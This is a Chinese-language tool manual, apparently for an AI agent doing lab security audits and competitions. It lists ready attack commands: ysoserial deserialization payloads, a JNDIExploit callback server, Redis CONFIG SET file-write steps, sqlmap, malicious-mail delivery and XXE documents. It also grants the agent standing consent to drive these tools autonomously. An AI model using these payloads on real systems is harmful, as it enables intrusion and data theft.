# 已部署工具调用手册（本机实测 · 2026-11-17；2026-11-21 增补 W1–W7）

> 配合 `D:\among-skills\部署指南.md` 使用。本文是**调用侧**：每个工具怎么敲、在哪敲、限制是什么。
> **2026-11-21 全量部署补充**：按部署指南 W1–W7 已补齐工具链，完整清单与版本见 `D:\among-skills\deploy\DEPLOY-REPORT.md`，逐波脚本在 `D:\among-skills\deploy\waves\`，一键重跑 `wsl -d Ubuntu-24.04 -- bash /mnt/d/among-skills/deploy/waves/run-all.sh`。新增可用：valgrind/clang18/qpdf/meson/ninja/strace/ltrace/ruby3.2/erlang25/rebar3 3.19(apt版) · openpyxl/uv/pnpm/composer · Go1.27.3+dlv · Rust1.100+cargo-fuzz(rsproxy 镜像) · .NET8 · bazelisk/afl++ · **ollama 走 Docker 容器 `among-ollama`（11434，模型 qwen2.5:3b 已就绪，推理实测通过）**——智能体题 LLM 后端指向 `http://127.0.0.1:11434/v1`。注意：bazelisk 首次运行需另配 bazel 二进制来源（GitHub 被代理阻断）；mariadb root 无密码直连不可用（既有账号策略）。
> 原则：调用开销最小化——能用 among 内置零依赖工具（repro-runner/impact-check）就不开 GUI；专项工具命中才上。
> 架构：宿主 Windows = 分析侧 + Burp + 浏览器自动化；WSL Ubuntu-24.04 = 实验场（**NAT 模式，宿主可直打 WSL IP**）。

## 〇、部署地图（实测就位）

| 位置 | 内容 |
|---|---|
| `D:\among-skills\BurpSuite V2025.2\` | Burp + 私有 JRE（OpenJDK 22，`jre\bin\java.exe` 兼作宿主 Java 运行时） |
| `D:\among-skills\jars\` | ysoserial.jar / JNDIExploit.jar / shiro_attack.jar + **README.txt（Java 限制必读）** |
| WSL `/usr/bin`、`~/.local/bin` | psql/sqlite3/swaks/7z/bsdtar/tcpdump/soffice/sqlmap/olevba/semgrep |
| WSL 服务（运行中） | mariadb 3306 · redis 6379 · dovecot 143 · postfix 25 |
| WSL docker 镜像 | roundcube/roundcubemail:1.7.6-apache · onlyoffice/documentserver · dify 全栈 |
| WSL 已有 | node · java(17) · mvn · gcc/cmake · nc/socat · redis-cli/mariadb · python3-requests |
| 宿主已有 | Node 24 · Python 3.12+requests · curl · ZCode 浏览器自动化（browser-use 技能） |

**取 WSL IP**（宿主侧打靶/截图用）：`wsl -d Ubuntu-24.04 -- hostname -I`（首段即 NAT IP，如 192.168.6.131）。

## 一、Java 利用链（Web 赛道 · 限制最多，先读这节）

**环境限制**（jars/README.txt 实测）：ysoserial 0.0.6 编译于 Java 8，宿主 JRE 22 / WSL java 17 直接跑会报 `InaccessibleObjectException`（JPMS 封装）。**必须加 --add-opens**：

```bash
# 宿主侧（复用 Burp JRE，不另装 JDK）：
"D:\among-skills\BurpSuite V2025.2\BurpSuite V2025.2\jre\bin\java.exe" ^
  --add-opens=java.base/java.net=ALL-UNNAMED ^
  --add-opens=java.management/javax.management=ALL-UNNAMED ^
  --add-opens=java.base/java.lang.reflect=ALL-UNNAMED ^
  --add-opens=java.base/java.util=ALL-UNNAMED ^
  -jar D:\among-skills\jars\ysoserial.jar CommonsCollections6 "calc" > cc6.ser

# WSL 侧（java 17，同样加 --add-opens）：
java --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED \
  -jar /mnt/d/among-skills/jars/ysoserial.jar CommonsCollections6 "touch /tmp/pwned"
```

- **可用链**：URLDNS（探测，261B）/ **CommonsCollections6**（执行，1279B）/ BeanShell1。
- **CC5 不可用**（Java 22 字段类型变更）——**一律用 CC6 替代**，不影响若依 rememberMe 场景。
- **shiro_attack.jar 是 JavaFX GUI**，两侧 JRE 都不含 JavaFX，`-jar` 报 `NoClassDefFoundError: javafx/...`——**非硬依赖，跳过**；若依 rememberMe 直接用 ysoserial CC6 链构造 payload（更轻量）：先 URLDNS 探密钥是否硬编码（web-sca 已定位 ShiroConfig setCipherKey），再 CC6 打。
- JNDIExploit（fastjson/log4j）：`java -jar JNDIExploit.jar -i <宿主IP> -p 8888`（起 LDAP/HTTP 服务），配合目标出网；靶场内用 nc canary 替代回连。

## 二、五赛道主力调用（命中才上，轻量优先）

### Web
```bash
sqlmap -u "http://<WSL_IP>/api?id=1" --batch --dbs          # 注入确认后批量；单发先 curl
# 若依起靶（mvn/mariadb/redis 全已有）：
cd ~/targets/ruoyi && mvn -q -DskipTests package && java -jar ruoyi-admin/target/ruoyi-admin.jar
```
交互改包/Intruder/Collaborator → 开 Burp（宿主）；脚本化重放 → repro-runner。

### 数据库
```bash
redis-cli -h 127.0.0.1 CONFIG SET dir /tmp                  # 命令分发表副作用面
redis-cli -h 127.0.0.1 CONFIG SET dbfilename evil.rdb
mariadb -h 127.0.0.1 -uroot ry                              # RuoYi 用自己的账号，root 无密直连失败不影响
psql -h 127.0.0.1 -U postgres                               # COPY PROGRAM 面
sqlite3 test.db                                             # ATTACH / load_extension
```
裸协议畸形 → repro-runner tcp 步骤（零依赖）或 nc。

### 邮件
```bash
swaks --to victim@lab.test --from attacker@x.test --server 127.0.0.1:25 \
  --body @evil-mail.eml --header "Subject: =?utf-8?B?...?="   # 投递恶意邮件（XSS 载荷/头注入）
openssl s_client -starttls smtp -connect 127.0.0.1:25         # 协议手工对话
docker run -d -p 8000:80 roundcube/roundcubemail:1.7.6-apache # webmail 起靶
```
渲染链 XSS 验证：投递 → 浏览器登录 webmail 看邮件 → **截图**（§三）。

### 办公
```bash
node scripts/docx-evil.mjs --mode xxe --out evil.docx         # 构造（among 内置）
7z l evil.docx                                                # 检查成员路径（zip-slip）
soffice --headless --convert-to pdf evil.docx                 # 渲染/崩溃验证（先试替代证据）
docker run -d -p 8081:80 onlyoffice/documentserver:latest     # 起靶（JWT 默认密钥面）
olevba evil.doc                                               # 宏分析
```

### 智能体
```bash
cd ~/targets/dify/docker && docker compose up -d              # 全栈镜像已拉
npx n8n                                                       # 零安装工作流引擎备选
# API 面主力 = requests/curl + repro-runner（鉴权矩阵逐路由）
```

## 三、截图取证（Step 5.5 像素证据 · 实测打通）

**主力 = 宿主 ZCode 浏览器自动化（browser-use 技能）直打 WSL IP**（NAT 实测可达，无需 WSL chromium）。

调用 recipe（`mcp__node_repl__js`，每次新内核都要 bootstrap）：
```js
const root = process.env.ZCODE_PLUGIN_ROOT ?? process.env.CLAUDE_PLUGIN_ROOT;
const { join } = await import("node:path"); const { pathToFileURL } = await import("node:url");
const { setupBrowserRuntime } = await import(pathToFileURL(join(root,"scripts","browser-client.mjs")).href);
await setupBrowserRuntime({ globals: globalThis });
const tab = await agent.browsers.open("http://<WSL_IP>:<port>/");   // 复用同站标签
await tab.playwright.waitForLoadState({ state: "domcontentloaded" });
await tab.setViewportSize({ width: 1280, height: 900 });
const shot = await tab.screenshot();
const { writeFileSync } = await import("node:fs");
writeFileSync("<工作区>/evidence/F-XX/NN-<name>.png", shot);        // NN=对应步骤序号
await nodeRepl.emitImage(shot);                                    // 必须同 cell emit
```
- 实测：XSS canary 靶 `http://192.168.6.131:8000` → 76KB PNG 落盘 evidence/F-04/02-xss-popup.png ✓
- **真实工具"运行当下"截图（N9 shell 回显/Burp 窗口 · 2026-11-22 实测打通，首选 mintty）**：危害证明截图须是**工具正在运行复现的画面**，不是"把输出存成 .txt 再用编辑器打开截屏"（后者只是输出文件视图，不够格）。本机实测约束与解法：
  - **PrintWindow 对 GPU 渲染窗返回空白**：VS Code 打开 .c/.java 等代码文件、Win11 新版 Notepad、cmd/conhost 控制台均空白；**VS Code 打开纯 .txt 是软件渲染可截**（故输出文件视图用 VS Code+.txt）。
  - **CopyFromScreen 会被活跃会话（ZCode/WorkBuddy）抢前景误截私人内容**（已两次按硬规则删除）——**禁用其截工具窗**。
  - **解法：mintty（Git Bash 终端，GDI/Cairo 渲染，PrintWindow 可截）承载实时复现**：
    ```bash
    # 复现命令落脚本（WSL 内执行；脚本去 CRLF），mintty 直接跑 wsl，MSYS_NO_PATHCONV=1 防 /mnt 路径被转换
    MSYS_NO_PATHCONV=1 mintty --title AUDIT<NN>LIVE --hold always -e wsl -d Ubuntu-24.04 -- bash /mnt/<ws>/lab-scripts/live<NN>.sh &
    sleep <等待复现完成>
    powershell -File scripts/hwnd-shot.ps1 -match "AUDIT<NN>LIVE" -shot evidence/F-XX/NN-tool-shell-live.png
    ```
    `hwnd-shot.ps1`（工作区 lab-scripts/）= EnumWindows 按标题精确匹配 HWND + PrintWindow 该 HWND 自身像素 + 空白检测 + provenance 侧车；**只截目标终端窗，与前景无关，隐私安全**。mintty 跑 Git Bash 时 `~`=Windows home，故复现脚本必须经 `wsl -- bash` 在 WSL 内执行（`~/targets` 才正确）。
  - 实测：06 ASan 堆溢出 / 49 StackOverflow / 44 PHP O(n²) / 03 go test RED 四题终端实时画面均成功落盘（标题 AUDITnnLIVE，含完整工具输出）。
  - **每张截后 Read 核验**：画面须含工具关键输出行（ASan 报告/FAIL/计时）；误涉私人内容立即删+换法。
- **Windows 编辑器/工具窗口取证默认首选 `win-shot.ps1`（2026-11-19 P0 收编）**：`powershell -NoProfile -ExecutionPolicy Bypass -File scripts/win-shot.ps1 -TargetPid <PID> -shot <out.png>`。PrintWindow(PW_RENDERFULLCONTENT) 截目标窗口**自身像素**，抗前景遮挡——gui-click 的 CopyFromScreen 截屏幕区域，曾被活跃会话窗口（ZCode/WorkBuddy）在置前 sleep 间隙抢前景误截私人内容（已按硬规则删除）。win-shot 带空白检测 + provenance 侧车含 method 字段。**每张截后 Read 核验关键行/窗口标题在画面中**；VS Code 信任弹窗挡关键行时用 `code --new-window --disable-workspace-trust --goto file:line` 新窗口重截。gui-click 仅用于需点击的 GUI 操作（参数已改名 -TargetPid）。
- 命名/分级/脱敏纪律见 local-lab §8 与 SKILL.md Step 5.5（**危害证明默认全部真实工具截图，无纯协议豁免**；视觉类必须实害像素；额外协议细节可不重复截图）
- **取景与隐私（2026-11-18）**：clip 到证据区域/窗口区域（gui-click.ps1 -shot 默认窗口 clip）；全屏视觉读每洞≤1 张；误涉用户私人内容（聊天/邮件）的截图**立即删除、永不入交付物**；报告嵌入副本降采样长边≤1600px，原件留 evidence/
- 无 GUI/浏览器不可达时：替代证据（崩溃日志/canary 命中/响应差异）+ 报告注明"像素靶场补"。**替代证据是文本/日志，不是合成图——严禁自生成图片顶替真实截图（§八硬规则）**

## 四、调用开销阶梯（选最轻形态）

```
HTTP 重放/证据: repro-runner(~0.1s) → curl → Burp Repeater(GUI已开) → 浏览器
OOB/盲洞:      nc -lk(即时) → Burp Collaborator
数据库:        原生 CLI(即时)
SQLi:          单发 curl → 批量 sqlmap
Java 链:       java -jar --add-opens(1-2s,现有 JRE,CC6)
办公渲染:      替代证据优先 → 必须像素才 soffice
截图:          浏览器自动化打 WSL IP → (无GUI)替代证据
起靶:          练习期常驻 → 比赛日主办方靶场
```

> **阶梯边界（2026-11-22 Fix3，消除与 N7/N9 的反向 tension）**：本阶梯的"选最轻/能不开 GUI 就不开"**只适用于采集与稳定性连测**（repro-runner 文本断言、--repeat）。**危害证明截图不走最小化豁免**——N7/N9 要求 High/Critical 危害证明须真实工具运行画面（mintty 终端/Burp/sqlmap 等，§三），由 impact-check/report-pack 机器门强制（非视觉类不豁免）。文本阶梯产出的是*采集证据*，不是*危害证明截图*；二者并行，不可用前者替代后者。"办公渲染替代证据优先"同理仅限采集层，危害证明像素仍须真实工具画面。

## 五、比赛日便携包

`D:\among-skills\portable-kit\`：among-scripts/（零依赖 Node）+ swaks（单文件）+ sqlmap/（纯 python）+ jars 引用。
靶场限制安装时拷走即用；Burp 宿主打靶场 URL；canary 只起在靶场允许网络。

## 六、Burp 使用 SOP（2026-11-18 实测回灌）

**已验证事实（loader 版 V2025.2）**：① `--config-file` 的 request_listeners 配置**被忽略**；② **出厂零监听**（Proxy 页横幅 "No proxy listeners are currently running"）；③ 随机回环端口（如 53126/59328）是内部端点**非代理**（204 空响应是红鲱鱼）；④ TaskStop 不杀 java 子进程 → 双实例（用 lab-ctl 清理）。
**SOP（三级制 · 2026-11-19 默认自主）**：启动（--project-file 新工程）→ `lab-ctl status` / Get-NetTCPConnection **验监听** → 无监听：GUI Proxy 横幅 "Add Proxy listener" 填端口 OK（**自主 gui-click 完成，用户已 standing consent，不请代点**）→ 攻击流量经 `curl -x http://127.0.0.1:<port>` 转发（T1，repro-runner 逐字节证据并行）→ **危害证明默认走 T2/T3**：Repeater 改包重放截真实响应窗口、Intruder/Collaborator 按需，`gui-click.ps1 -NoClick -TargetPid <BurpPID> -shot` 抓真实画面（不再"用户要截图才截"）。
**GUI 自动化**：用 `scripts/gui-click.ps1`（DPI 感知/PID 置前/窗口 clip/隐私硬规则）；坐标以当次截屏实测；窗口最大化/移动后旧坐标作废；卡壳 >5min → 换路径/换工具自主重试（默认不请用户代点）。

## 七、Word/PDF 交付 runbook（默认三格式齐出 · N6 · 2026-11-19 修订；2026-11-18 实测打通）

> 默认交付 = evidence/ 截图证据 + `report-pack.mjs --writeup` 产 writeup-draft.md（必要截图已插入），**word/pdf 默认由同一 writeup 转换齐出**；**两条路线**：docx-editor-cn 正式排版（优先，Word 原生公式/三线表/学术字体）与 Edge HTML 版式（视觉重报告）。poc/ 不进交付，pics/ 等其他产物仅显式索取。

- **交付边界（N6-R2 · 2026-11-19 用户要求）**：`evidence/` 为**必备交付且不得为空**——内涵关键步骤截图：源码调用链 `NN-src-chain.png` 任何情形必产（无靶场静态审计也按 §八 recipe 截真实编辑器画面），有靶场叠加工具/实害像素；**evidence 截图同时是报告插图素材**（降采样副本入 `report/writeup-assets/` 插根因/危害证明节）。**不交付**：`pages/` 等验收渲染页目录（临时目录，验收闭环后即删）、`COVERAGE.md` / `EXPERIMENT.md`（内部台账留工作区根供工具消费，不复制进 report/、不列交付清单；结论以正文节进报告）。

- **docx 路线（正式排版优先 · 2026-11-19 实测打通）**：`node ~/.zcode/skills/docx-editor-cn/scripts/new_doc.js <工作区>/report/writeup-draft.md <工作区>/report/writeup.docx --pdf`。writeup 的管道表格（hop 表/风险矩阵）、围栏代码（PoC/请求响应）、行内代码、加粗、writeup-assets/ 相对路径证据图全部支持；`to_pdf.py` 双引擎（LibreOffice headless 优先 / Windows Word COM 回退），**StarBasic 宏先更新 TOC/SEQ 域再导出**（headless 直转目录为空页），并在暂存副本做 `m:nary`→算符+上下标兼容（LO 隐藏上限占位框缺陷；交付 docx 不受影响）；Linux 需 CJK 字体（fonts-noto-cjk）。技能全文见 `~/.zcode/skills/docx-editor-cn/SKILL.md`。
- **引擎（HTML 版式路线）**：Edge 无头矢量打印（在盘免安装）：`"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --headless=new --disable-gpu --no-sandbox --user-data-dir=<隔离目录> --print-to-pdf=<out.pdf> --print-to-pdf-no-header --virtual-time-budget=15000 file:///<html>`。playwright/Chromium 缺失不阻塞；pdf 技能仅设计重交付才加载全文。
- **HTML 约定**：@page A4 边距；图片相对路径（writeup-assets/）；figure 块级 break-inside:avoid；**禁强制分页**（近空页根因）；证据图先裁剪内容区再嵌入；核心三信息点骨架用 `report-pack.mjs --writeup`。
- **QA 链**：`pdf-preflight.mjs` 几何预检（填充率≥60%/末页≥40%/空页/越界）→ 修版式 → visual-judge（聚焦字形/实害视觉/图注；几何已由预检保证）→ pymupdf 置元数据 → pdf_qa.py（WARN 非阻塞）。**渲染页放临时目录（如 `<ws>/.qa-pages`），验收闭环后即删——pages/ 不进交付（N6-R2）**。docx 排版补丁实测：表格行 `<w:cantSplit/>` 防跨页拆行、图片段落 `<w:keepNext/>` 保图与图注同页；图注用纯文本（docx-editor-cn 不解析单星号整段斜体，星号会字面残留）。
- **调用约定**：python 一律 `-I -X utf8`（Git Bash GBK 控制台遇 CJK/↔ 输出崩溃）；读文件用 Read 工具而非 Bash cat（Edit 前置）；validate 类输出一次调用内解析。
- **judge dispatch 模板**：给预渲染 PNG 路径清单 + 注明"几何/填充率已由 pdf-preflight 保证；聚焦字形/实害视觉/图注对应；证据截图内部 UI 文字小属正常不因此 fail"。**基线判据（2026-11-19 五轮返工收敛回灌）**：行号数字不得断裂（连字符/逗号处折行可接受）；标识符词中折行内容完整可读可接受；表格行不跨页拆碎片（cantSplit）；图与图注同页（keepNext）；图注无 markdown 星号残留（纯文本）；标题不孤立页底；无动态截图=审计边界声明不算缺陷。**渲染页放临时目录（.qa-pages），验收闭环后即删，pages/ 不交付（N6-R2）**。
- **docx 排版补丁（2026-11-19 P1）**：`new_doc.js` 产 docx 后必跑 `python -I scripts/docx-layout-patch.py <writeup.docx>`（表格行 cantSplit + 图片段落 keepNext）再转 PDF；图注用纯文本（单星号整段斜体不被 docx-editor-cn 解析，星号字面残留）。
- **PDF 被查看器锁定（2026-11-19 实测）**：soffice 转 PDF 报 Io Abort 0x11b = 目标 pdf 被查看器持有句柄。recipe：先转临时名（copy docx 为 qa-final.docx 再转）→ os.replace 回 writeup.pdf；若 replace 拒绝访问，先用 pdf 插件 open_document 切换查看器目标（工作区副本）释放句柄再替换。

## 八、证明工具优先与实害证明阶梯（N7-N9 · 2026-11-19 · 2026-11-19 修订：严禁自生成图）

> **硬规则（证据截图真实性 · 不可越过）**：报告 evidence 用的每一张截图必须是**真实复现工具/真实源码的屏幕 capture**，由截图工具（`gui-click.ps1 -shot`/`-NoClick` 窗口 clip、浏览器 `tab.screenshot()`）从真实画面抓取。
> **严禁 AI 自生成/合成任何图片充当证据**——包括但不限于：把代码摘录或证据文本重新排版成 annotated HTML 再 Edge 截屏、用绘图库画示意图/调用链图、AI 生图、把文本证据渲染成"终端风格"图片。这类合成图**不是证据**，不得入 evidence/、不得入报告。
> 文本证据（repro-runner 逐字节请求响应）仍是协议类主证据；截图是**真实像素补位**，只能用真实复现画面，不能用合成图替代真实复现。无 GUI/工具不可达时如实留文本证据并在报告注明"像素证据靶场补"，**不得用合成图顶替**。

**默认强制 + standing consent（2026-11-19 修订）**：**危害证明环节默认全部用真实工具复现并截真实画面**——调用 `D:\among-skills\` 下工具（部署地图 §〇）：Burp（改包/重放/响应窗口截图）、jars（ysoserial CC6 等 Java 链）、sqlmap（SQLi 真实 dump）、swaks（邮件投递）、soffice（文档渲染）、docker（起靶）、shell（命令回显/会话）。**用户已默认授权自主驱动这些工具（含 GUI 自动化），无需逐次确认、不请用户代点**。工具选型匹配证明类型；repro-runner/curl 文本证据可作补充与稳定性连测，但**危害证明主体须真实工具复现+真实截图，不得仅以文本或合成图结案**。隐私硬规则与"仅限授权合成靶场"仍生效。
**实害证明阶梯**（仅授权合成靶场；禁对真实生产重放读真实 PII）：

| 声称 | 最低合格证明（**真实工具截图**，截图工具抓取） |
|---|---|
| 窃取信息/任意读 | Burp Repeater 真实响应窗口截到靶标敏感内容/他人账号数据回显，canary 内容匹配 |
| 拿服务器权限/RCE | 真实 shell 会话窗口命令执行回显 / canary 文件落地 / Burp Collaborator 回调命中截图 |
| 越权/IDOR | 浏览器/Burp 截到 A 身份拿到 B 数据的真实界面（双账号对照） |
| XSS | 受害者上下文执行像素（浏览器真实弹窗）+ Burp 真实请求链 |

**关键步骤截图命名**：`evidence/F-XX/NN-tool-<tool>-<name>.png`（NN=步骤序号，验证当下留存）；源码调用链截图 `NN-src-chain.png`。每张工具截图配 provenance 侧车 `NN-tool-<tool>-<name>.png.json`（gui-click.ps1 自动生成：工具/PID/窗口标题/时间/捕获区域），证明截图来自真实画面。

**危害证明截图 recipe（真实工具复现 → 截图工具抓取）**：
1. 起靶 + 埋 canary（local-lab §8）→ 用真实工具复现：Burp Repeater 发改包请求 / sqlmap dump / shell 执行命令 / 浏览器登录越权。
2. 工具窗口显示出实害（他人数据回显/命令输出/canary 命中）的**当下**，用截图工具抓窗口区域：
   `powershell -NoProfile -ExecutionPolicy Bypass -File scripts/gui-click.ps1 -NoClick -TargetPid <工具PID> -shot evidence/F-XX/NN-tool-burp-<name>.png`
   （`-NoClick` 只置前窗口+截屏不点击；Burp GUI 多步操作按 §六 SOP **自主完成，用户已 standing consent 不代点**；卡壳 >5min 换路径自主重试）。
3. 浏览器实害（XSS/越权界面）用 `tab.screenshot({clip})`（§三）；同 cell emitImage。
4. 脱敏后落盘；provenance 侧车随图保存。

**源码调用链截图 recipe（真实源码画面，非合成图）**：截**真实源码文件**在编辑器中的画面，与 hop 表互补——
1. VS Code 打开真实文件并定位关键行：`code --goto "<目标绝对路径>:<行号>"`（本机 `/d/Microsoft VS Code/bin/code`）；多 hop 可分屏或逐文件打开。
2. 编辑器窗口显示出真实代码（含行号/语法高亮，文件路径可见）时，截图工具抓窗口：
   `powershell ... -File scripts/gui-click.ps1 -NoClick -TargetPid <CodePID> -shot evidence/F-XX/NN-src-chain.png`
3. 无编辑器 GUI 时退而求其次：用只读查看器打开**真实文件字节**（如 `less`/浏览器渲染真实文件）截屏；**仍禁止把摘录重排成 annotated HTML 再截屏**。
4. 截图须能看出真实调用链（关键函数/行号在画面中）， hop 表负责逐 hop 文字判定，图负责"代码确实长这样"的像素佐证。

**报告插入**：`report-pack --writeup` 按命名自动分类：src→根因节、tool→危害证明节优先、rest→决定性瞬间（视觉类全部/其余 1 张）。插入前核验 provenance 侧车存在（无侧车的 PNG 视为来源不明，亮缺口）。